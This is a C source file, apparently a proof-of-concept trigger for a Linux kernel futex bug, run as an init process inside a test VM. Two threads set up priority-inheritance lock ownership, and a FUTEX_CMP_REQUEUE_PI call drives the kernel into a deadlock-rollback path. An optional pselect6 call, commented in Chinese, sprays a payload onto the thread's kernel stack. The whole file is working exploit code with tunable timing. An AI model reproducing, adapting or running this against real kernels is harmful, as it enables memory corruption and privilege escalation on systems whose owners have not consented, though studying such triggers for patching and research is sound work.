#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <unistd.h>
#include <fcntl.h>
#include <sched.h>
#include <pthread.h>
#include <sys/mman.h>
#include <sys/mount.h>
#include <sys/stat.h>
#include <sys/prctl.h>
#include <sys/syscall.h>
#include <sys/select.h>
#include <sys/time.h>

#define FUTEX_WAIT            0
#define FUTEX_LOCK_PI         6
#define FUTEX_UNLOCK_PI       7
#define FUTEX_CMP_REQUEUE_PI  12
#define FUTEX_WAIT_REQUEUE_PI 11
#define PF                    128
static int *Bf, *L, *L2;
static int cfd;
static volatile int w_owns_bf, h_owns_l, hb_enter, w_waiting;
static void con(const char *s){ if(cfd>=0) write(cfd,s,strlen(s)); }
static void con2(const char *t, long v){ char b[96]; int n=snprintf(b,sizeof b,"[pw5] %s=%ld\n",t,v); if(cfd>=0)write(cfd,b,n); }
static int fut(int *u,int op,int val,void *to,int *u2,int v3){
    long r=syscall(SYS_futex,u,op|PF,val,to,u2,v3);
    return r<0? -errno : (int)r;
}
static void *w_thr(void *a){
    prctl(PR_SET_NAME,"PWW",0,0,0);
    con2("W lock_pi(Bf)",fut(Bf,FUTEX_LOCK_PI,0,NULL,NULL,0));
    w_owns_bf=1;
    while(!(h_owns_l&&hb_enter)) usleep(1000);
    w_waiting=1;
    con2("W WAIT_REQUEUE_PI",fut(L2,FUTEX_WAIT_REQUEUE_PI,0,NULL,L,0));
    return 0;
}
static void *hb_thr(void *a){
    prctl(PR_SET_NAME,"PWHB",0,0,0);
    con2("HB lock_pi(L)",fut(L,FUTEX_LOCK_PI,0,NULL,NULL,0));
    h_owns_l=1;
    while(!w_owns_bf) usleep(1000);
    hb_enter=1;
    con2("HB lock_pi(Bf) [blocks]",fut(Bf,FUTEX_LOCK_PI,0,NULL,NULL,0));
    return 0;
}
int main(void){
    mkdir("/proc",0755); mkdir("/dev",0755);
    mount("proc","/proc","proc",0,NULL); mount("devtmpfs","/dev","devtmpfs",0,NULL);
    cfd=open("/dev/console",O_WRONLY);
    char *m=mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
    Bf=(int*)m; L=(int*)(m+64); L2=(int*)(m+128); *Bf=*L=*L2=0;
    int np=0;
    if(getenv("PW_PS")){                    /* 可选：先在同线程栈上打 payload */
        struct timeval tv={0,0}; unsigned char fs[3*64]; memset(fs,0,sizeof fs);
        con("[pw5] pselect stamp\n");
        syscall(SYS_pselect6,320,fs,fs+64,fs+128,&tv,(void*)0);
    }
    pthread_t w,hb; pthread_create(&w,NULL,w_thr,NULL); pthread_create(&hb,NULL,hb_thr,NULL);
    while(!(w_owns_bf&&h_owns_l&&hb_enter&&w_waiting)) usleep(1000);
    { const char *d=getenv("PW_DELAY"); long ms = d&&d[0] ? strtol(d,NULL,0) : 300;
      usleep(ms*1000); }
    np=fut(L2,FUTEX_CMP_REQUEUE_PI,1,(void*)1,L,0);
    con2("M CMP_REQUEUE_PI",np);
    if(np==-35) con("[pw5] GOT -EDEADLK (rollback => remove_waiter)\n");
    for(;;) sleep(1);
}
